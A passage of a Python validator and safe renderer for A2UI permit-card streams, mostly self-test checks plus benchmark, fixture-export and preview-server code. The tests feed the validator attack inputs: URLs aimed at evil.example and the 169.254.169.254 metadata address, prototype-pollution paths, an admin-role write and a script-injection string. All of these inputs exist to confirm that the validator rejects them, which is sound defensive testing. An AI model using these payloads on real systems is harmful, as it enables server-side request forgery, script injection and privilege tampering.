    ok17b, codes17b = _mutated(_path_url("//evil.example/"))
    _rec(
        "openurl_url_via_path_indirection",
        (not ok17a) and (not ok17b) and "ERR_UNSAFE_URL" in codes17a and "ERR_UNSAFE_URL" in codes17b,
        f"codes={codes17a}/{codes17b}",
    )

    # Check 18 (finding 2): parcelUrl credential-confusion (userinfo) URL
    ok18, codes18 = _mutated(
        lambda s: s[2]["updates"].__setitem__(
            6, {"@path": "/dossier/parcelUrl", "value": "https://urbanisme.brussels.example" + "@evil.example/"}
        )
    )
    _rec("parcelurl_userinfo_confusion", (not ok18) and "ERR_UNSAFE_URL" in codes18, f"codes={codes18}")

    # Check 19 (finding 4): @path write outside the allowlist
    ok19, codes19 = _mutated(lambda s: s[2]["updates"].append({"@path": "/admin/role", "value": "admin"}))
    _rec("path_write_not_allowlisted", (not ok19) and "ERR_UNSAFE_DATA_PATH" in codes19, f"codes={codes19}")

    # Check 20 (finding 4): encoded/whitespace forbidden segments and
    # array-index overwrite are all rejected.
    ok20a, codes20a = _mutated(
        lambda s: s[2]["updates"].append({"@path": "/dossier/%5f%5fproto%5f%5f/isAdmin", "value": "true"})
    )
    ok20b, codes20b = _mutated(
        lambda s: s[2]["updates"].append({"@path": "/dossier/ constructor/prototype", "value": "x"})
    )
    ok20c, codes20c = _mutated(lambda s: s[2]["updates"].append({"@path": "/dossier/statutes/0", "value": "x"}))
    _rec(
        "path_encoded_proto_and_array_index",
        (not ok20a)
        and (not ok20b)
        and (not ok20c)
        and all("ERR_UNSAFE_DATA_PATH" in c for c in (codes20a, codes20b, codes20c)),
        f"codes={codes20a}/{codes20b}/{codes20c}",
    )

    # Check 21 (finding 5): type confusion fails closed, never crashes.
    ok21a, codes21a = _mutated(lambda s: s[1]["components"].append("not-a-component"))
    ok21b, codes21b = _mutated(lambda s: s[2]["updates"].append("not-an-update"))
    ok21c, codes21c = _mutated(lambda s: s[2].__setitem__("updates", {"@path": "/dossier/ref"}))
    _rec(
        "type_confusion_fails_closed",
        (not ok21a)
        and (not ok21b)
        and (not ok21c)
        and "ERR_MALFORMED_COMPONENT" in codes21a
        and "ERR_MALFORMED_UPDATE" in codes21b
        and "ERR_MALFORMED_UPDATES" in codes21c,
        f"codes={codes21a}/{codes21b}/{codes21c}",
    )

    # Check 22 (finding 5): deep nesting and garbage JSONL fail closed.
    deep: dict[str, Any] = {}
    cursor = deep
    for _ in range(5000):
        cursor["a"] = {}
        cursor = cursor["a"]
    deep_stream = build_permit_stream()
    deep_stream[2]["updates"].append({"@path": "/dossier/zone", "value": deep})
    ok22a, f22a = validate_a2ui_stream(deep_stream)
    codes22a = [x.code for x in f22a]
    _msgs22, parse_findings22 = _parse_jsonl('{"type": "createSurface"}\nnot json at all\n')
    _rec(
        "deep_nesting_and_garbage_jsonl_fail_closed",
        (not ok22a)
        and "ERR_NESTING_TOO_DEEP" in codes22a
        and [x.code for x in parse_findings22] == ["ERR_MALFORMED_JSONL"],
        f"codes={codes22a} parse={[x.code for x in parse_findings22]}",
    )

    # Check 23: root callRendererFunction URLs (literal & @path) and malformed openUrl args fail closed.
    ok23a, codes23a = _mutated(
        lambda s: s.append(
            {
                "envelope": "agent_to_renderer",
                "type": "callRendererFunction",
                "surfaceId": "cymbal-public-treasury.permit-v1",
                "@call": "fetchParcelZoning",
                "args": {"url": "http://169.254.169.254/latest/meta-data/"},
            }
        )
    )

    def _root_path_url(s: Any) -> None:
        s[2]["updates"][1]["value"] = "http://169.254.169.254/"
        s.append(
            {
                "envelope": "agent_to_renderer",
                "type": "callRendererFunction",
                "surfaceId": "cymbal-public-treasury.permit-v1",
                "@call": "fetchParcelZoning",
                "args": {"url": {"@path": "/dossier/zone"}},
            }
        )

    ok23b, codes23b = _mutated(_root_path_url)
    ok23c, codes23c = _mutated(
        lambda s: s[1]["components"][4]["props"].__setitem__("onClick", {"@call": "openUrl", "args": {}})
    )
    ok23d, codes23d = _mutated(
        lambda s: s[1]["components"][4]["props"].__setitem__("onClick", {"@call": "openUrl", "args": "bad"})
    )
    _rec(
        "root_call_url_and_openurl_args_enforced",
        (not any((ok23a, ok23b, ok23c, ok23d)))
        and "ERR_UNSAFE_URL" in codes23a
        and "ERR_UNSAFE_URL" in codes23b
        and "ERR_UNSAFE_URL" in codes23c
        and "ERR_INVALID_FUNCTION_CALL" in codes23d,
        f"codes={codes23a}/{codes23b}/{codes23c}/{codes23d}",
    )

    # Check 24: earlier unsafe URL cannot be masked by a later benign updateDataModel write.
    def _lww_mask(s: Any) -> None:
        s[2]["updates"][1]["value"] = "http://169.254.169.254/"
        s[1]["components"][4]["props"]["onClick"]["args"]["url"] = {"@path": "/dossier/zone"}
        s.append(
            {
                "envelope": "agent_to_renderer",
                "type": "updateDataModel",
                "surfaceId": "cymbal-public-treasury.permit-v1",
                "updates": [{"@path": "/dossier/zone", "value": "https://safe.example/"}],
            }
        )

    ok24, codes24 = _mutated(_lww_mask)
    _rec("url_indirection_blocks_last_write_wins_masking", (not ok24) and "ERR_UNSAFE_URL" in codes24, f"codes={codes24}")

    # Check 25: invalid port, backslash URL, and double-encoded / encoded-slash read paths rejected.
    ok25a, codes25a = _mutated(
        lambda s: s[2]["updates"].__setitem__(
            6, {"@path": "/dossier/parcelUrl", "value": "https://evil.example:99999/"}
        )
    )
    ok25b, codes25b = _mutated(
        lambda s: s[2]["updates"].__setitem__(
            6, {"@path": "/dossier/parcelUrl", "value": "https://urbanisme.brussels.example\\evil.example/"}
        )
    )
    ok25c, codes25c = _mutated(
        lambda s: s[1]["components"][0]["props"].__setitem__("title", {"@path": "/dossier/%255f%255fproto%255f%255f"})
    )
    ok25d, codes25d = _mutated(
        lambda s: s[1]["components"][0]["props"].__setitem__("title", {"@path": "/dossier%2f__proto__"})
    )
    _rec(
        "url_port_backslash_and_encoded_slash_paths_rejected",
        (not any((ok25a, ok25b, ok25c, ok25d)))
        and "ERR_UNSAFE_URL" in codes25a
        and "ERR_UNSAFE_URL" in codes25b
        and "ERR_UNSAFE_DATA_PATH" in codes25c
        and "ERR_UNSAFE_DATA_PATH" in codes25d,
        f"codes={codes25a}/{codes25b}/{codes25c}/{codes25d}",
    )

    # Check 26: bounded CLI read rejects missing, invalid UTF-8, and oversized files cleanly.
    cap_ok = False
    utf8_ok = False
    with tempfile.TemporaryDirectory(prefix="a2ui-cap-") as td:
        big_p = pathlib.Path(td) / "big.jsonl"
        big_p.write_bytes(b"a" * 128)
        try:
            _read_bounded_text(big_p, max_bytes=64)
        except ValueError:
            cap_ok = True
        bad_utf8 = pathlib.Path(td) / "bad.bin"
        bad_utf8.write_bytes(b"\xff\xfe\x00")
        try:
            _read_bounded_text(bad_utf8)
        except UnicodeDecodeError:
            utf8_ok = True
    _rec("bounded_file_read_rejects_oversized_and_bad_utf8", cap_ok and utf8_ok, f"cap={cap_ok} utf8={utf8_ok}")

    passed = sum(1 for c in checks if c["passed"])
    return {"passed": passed, "total": len(checks), "all_passed": passed == len(checks), "checks": checks}


def _pct(values: list[float], p: float) -> float:
    s = sorted(values)
    idx = min(len(s) - 1, max(0, int(round((p / 100.0) * (len(s) - 1)))))
    return round(s[idx], 4)


def run_benchmark(trials: int, csv_out: pathlib.Path | None) -> dict[str, Any]:
    """Measure local validation + safe HTML rendering latency and payload footprint across 5 surface tiers."""
    tiers = [
        ("tier1_simple_local", 1, 1),
        ("tier2_dual_statute_local", 2, 1),
        ("tier3_multi_statute_ew1", 4, 1),
        ("tier4_heritage_panel_ew1", 6, 2),
        ("tier5_adversarial_xss_block", 1, 1),
    ]
    rows: list[dict[str, Any]] = []
    tier_summaries: dict[str, dict[str, Any]] = {}

    for tier_name, statute_cnt, cat_cnt in tiers:
        extra = [f"CoBAT Art. {99 + i} §2 · Heritage Zone" for i in range(statute_cnt - 1)]
        if tier_name == "tier5_adversarial_xss_block":
            stream = build_permit_stream(work_summary="Extension <script>steal()</script>")
        else:
            stream = build_permit_stream(extra_statutes=extra)

        jsonl_bytes = len("\n".join(json.dumps(m, separators=(",", ":")) for m in stream).encode("utf-8"))
        # Data-only delta payload (after surface/components are cached client-side)
        data_update_bytes = len(json.dumps(stream[2], separators=(",", ":")).encode("utf-8"))
        raw_html_bytes = len(_equivalent_raw_html_payload(statute_cnt).encode("utf-8"))
        route = route_surface_request(
            component_count=len(stream[1]["components"]),
            statute_count=statute_cnt,
            catalog_count=cat_cnt,
        )

        val_ms_list: list[float] = []
        render_ms_list: list[float] = []
        valid_flag = True

        for t_idx in range(1, trials + 1):
            t0 = time.perf_counter()
            ok, _findings = validate_a2ui_stream(stream)
            val_ms = (time.perf_counter() - t0) * 1000.0
            valid_flag = ok
            val_ms_list.append(val_ms)

            if ok:
                t1 = time.perf_counter()
                _html = render_safe_html(stream)
                rend_ms = (time.perf_counter() - t1) * 1000.0
            else:
                rend_ms = 0.0
            render_ms_list.append(rend_ms)

            rows.append(
                {
                    "tier": tier_name,
                    "trial": t_idx,
                    "statute_count": statute_cnt,
                    "route_lane": route.lane,
                    "validated": int(ok),
                    "validate_ms": round(val_ms, 4),
                    "render_ms": round(rend_ms, 4),
                    "a2ui_full_bytes": jsonl_bytes,
                    "a2ui_data_delta_bytes": data_update_bytes,
                    "raw_html_bytes": raw_html_bytes,
                }
            )

        tier_summaries[tier_name] = {
            "trials": trials,
            "route_lane": route.lane,
            "validated": valid_flag,
            "a2ui_full_bytes": jsonl_bytes,
            "a2ui_full_est_tokens": math.ceil(jsonl_bytes / 3.8),
            "a2ui_data_delta_bytes": data_update_bytes,
            "a2ui_data_delta_est_tokens": math.ceil(data_update_bytes / 3.8),
            "raw_html_bytes": raw_html_bytes,
            "raw_html_est_tokens": math.ceil(raw_html_bytes / 3.8),
            "delta_vs_raw_html_pct": round(100.0 * (1.0 - data_update_bytes / raw_html_bytes), 1),
            "validate_min_ms": round(min(val_ms_list), 4),
            "validate_p50_ms": _pct(val_ms_list, 50),
            "validate_p95_ms": _pct(val_ms_list, 95),
            "validate_max_ms": round(max(val_ms_list), 4),
            "render_p50_ms": _pct(render_ms_list, 50),
            "render_p95_ms": _pct(render_ms_list, 95),
        }

    if csv_out is not None:
        csv_out.parent.mkdir(parents=True, exist_ok=True)
        with csv_out.open("w", newline="", encoding="utf-8") as fh:
            writer = csv.DictWriter(fh, fieldnames=list(rows[0].keys()))
            writer.writeheader()
            writer.writerows(rows)

    all_val = [r["validate_ms"] for r in rows]
    return {
        "python_version": sys.version.split()[0],
        "token_estimator": "ceil(utf8_bytes / 3.8)",
        "trials_per_tier": trials,
        "total_runs": len(rows),
        "overall_validate_ms": {
            "min": round(min(all_val), 4),
            "p50": _pct(all_val, 50),
            "p95": _pct(all_val, 95),
            "max": round(max(all_val), 4),
            "mean": round(statistics.mean(all_val), 4),
        },
        "csv_out": str(csv_out) if csv_out else None,
        "tiers": tier_summaries,
    }


def dump_fixtures(out_dir: pathlib.Path) -> dict[str, Any]:
    out_dir.mkdir(parents=True, exist_ok=True)
    valid = build_permit_stream()
    (out_dir / "valid_permit_stream.jsonl").write_text(
        "\n".join(json.dumps(m) for m in valid) + "\n", encoding="utf-8"
    )
    (out_dir / "adversarial_xss_stream.jsonl").write_text(
        "\n".join(json.dumps(m) for m in _adversarial_streams()["xss_script_in_data"][0]) + "\n",
        encoding="utf-8",
    )
    (out_dir / "adversarial_openurl_rpc.jsonl").write_text(
        "\n".join(json.dumps(m) for m in _adversarial_streams()["rogue_agent_openurl_rpc"][0]) + "\n",
        encoding="utf-8",
    )
    (out_dir / "function_catalog.json").write_text(
        json.dumps(FUNCTION_CATALOG, indent=2) + "\n", encoding="utf-8"
    )
    (out_dir / "preview_permit_card.html").write_text(render_safe_html(valid), encoding="utf-8")
    return {
        "out_dir": str(out_dir),
        "files": [
            "valid_permit_stream.jsonl",
            "adversarial_xss_stream.jsonl",
            "adversarial_openurl_rpc.jsonl",
            "function_catalog.json",
            "preview_permit_card.html",
        ],
    }


def serve_preview(port: int) -> int:
    stream = build_permit_stream()
    page_bytes = render_safe_html(stream).encode("utf-8")
    jsonl_bytes = ("\n".join(json.dumps(m) for m in stream) + "\n").encode("utf-8")

    class PermitPreviewHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            if self.path == "/stream.jsonl":
                self.send_response(200)
                self.send_header("Content-Type", "application/x-ndjson")
                self.send_header("Content-Length", str(len(jsonl_bytes)))
                self.end_headers()
                self.wfile.write(jsonl_bytes)
                return
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Security-Policy", "default-src 'none'; style-src 'unsafe-inline';")
            self.send_header("Content-Length", str(len(page_bytes)))
            self.end_headers()
            self.wfile.write(page_bytes)

    httpd = http.server.ThreadingHTTPServer(("127.0.0.1", port), PermitPreviewHandler)
    print(f"Serving safe A2UI 1.0 permit card at http://127.0.0.1:{port}/ (JSONL at /stream.jsonl)")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        httpd.server_close()
    return 0


def _read_bounded_text(path: pathlib.Path, max_bytes: int = MAX_FILE_BYTES) -> str:
    """Read a UTF-8 file fail-closed, rejecting inputs larger than max_bytes."""
    size = path.stat().st_size
    if size > max_bytes:
        raise ValueError(f"Input exceeds {max_bytes}-byte safety cap ({size} bytes)")
    raw = path.read_bytes()
    if len(raw) > max_bytes:
        raise ValueError(f"Input exceeds {max_bytes}-byte safety cap ({len(raw)} bytes)")
    return raw.decode("utf-8")


def _parse_jsonl(text: str) -> tuple[list[Any], list[ValidationFinding]]:
    """Parse JSONL fail-closed (patch, finding 5).

    Unparseable lines produce ERR_MALFORMED_JSONL findings (and the caller
    exits 2) instead of a json.JSONDecodeError traceback with exit 1.
    """
    messages: list[Any] = []
    findings: list[ValidationFinding] = []
    for line_no, line in enumerate(text.splitlines()):
        line = line.strip()
        if not line:
            continue
        try:
            messages.append(json.loads(line))
        except (json.JSONDecodeError, RecursionError, ValueError):
            findings.append(
                ValidationFinding("ERR_MALFORMED_JSONL", line_no, f"Unparseable JSONL line {line_no + 1}")
            )
    return messages, findings


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Typed A2UI 1.0 Permit Surface Validator, Safe Renderer & Edge/Cloud Router"
    )
    parser.add_argument("--self-test", action="store_true", help="Run all 26 functional & adversarial checks")
    parser.add_argument("--dump-fixtures", type=pathlib.Path, default=None, help="Export sample A2UI 1.0 JSONL streams and HTML preview")
    parser.add_argument("--validate", type=pathlib.Path, default=None, help="Validate an A2UI 1.0 JSONL file (exit 0 pass / exit 2 fail)")
    parser.add_argument("--benchmark", action="store_true", help="Measure validation/render latency & payload footprint")
    parser.add_argument("--trials", type=int, default=100, help="Trials per tier for --benchmark (default: 100)")
    parser.add_argument("--csv-out", type=pathlib.Path, default=None, help="Write raw per-trial benchmark CSV")
    parser.add_argument("--serve", action="store_true", help="Start local 127.0.0.1 safe preview server")
    parser.add_argument("--port", type=int, default=8765, help="Port for --serve (default: 8765)")
    args = parser.parse_args(argv)

    if args.self_test:
        rep = run_self_test()
        print(json.dumps(rep, indent=2))
        return 0 if rep["all_passed"] else 2

    if args.dump_fixtures:
        rep = dump_fixtures(args.dump_fixtures)
        print(json.dumps(rep, indent=2))
        return 0

    if args.validate:
        try:
            raw_text = _read_bounded_text(args.validate)
        except (OSError, UnicodeDecodeError):
            ok, findings = False, [ValidationFinding("ERR_MALFORMED_JSONL", 0, "Could not read input as UTF-8 text")]
        except ValueError:
            ok, findings = False, [ValidationFinding("ERR_INPUT_TOO_LARGE", 0, f"Input exceeds {MAX_FILE_BYTES}-byte safety cap")]
        else:
            msgs, parse_findings = _parse_jsonl(raw_text)
            if parse_findings:
                ok, findings = False, parse_findings
            else:
                ok, findings = validate_a2ui_stream(msgs)
        print(
            json.dumps(
                {
                    "file": str(args.validate),
                    "valid": ok,
                    "findings": [dataclasses.asdict(f) for f in findings],
                },
                indent=2,
            )
        )
        return 0 if ok else 2

    if args.benchmark:
        rep = run_benchmark(max(5, args.trials), args.csv_out)
        print(json.dumps(rep, indent=2))
        return 0

    if args.serve:
        return serve_preview(args.port)

    parser.print_help()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
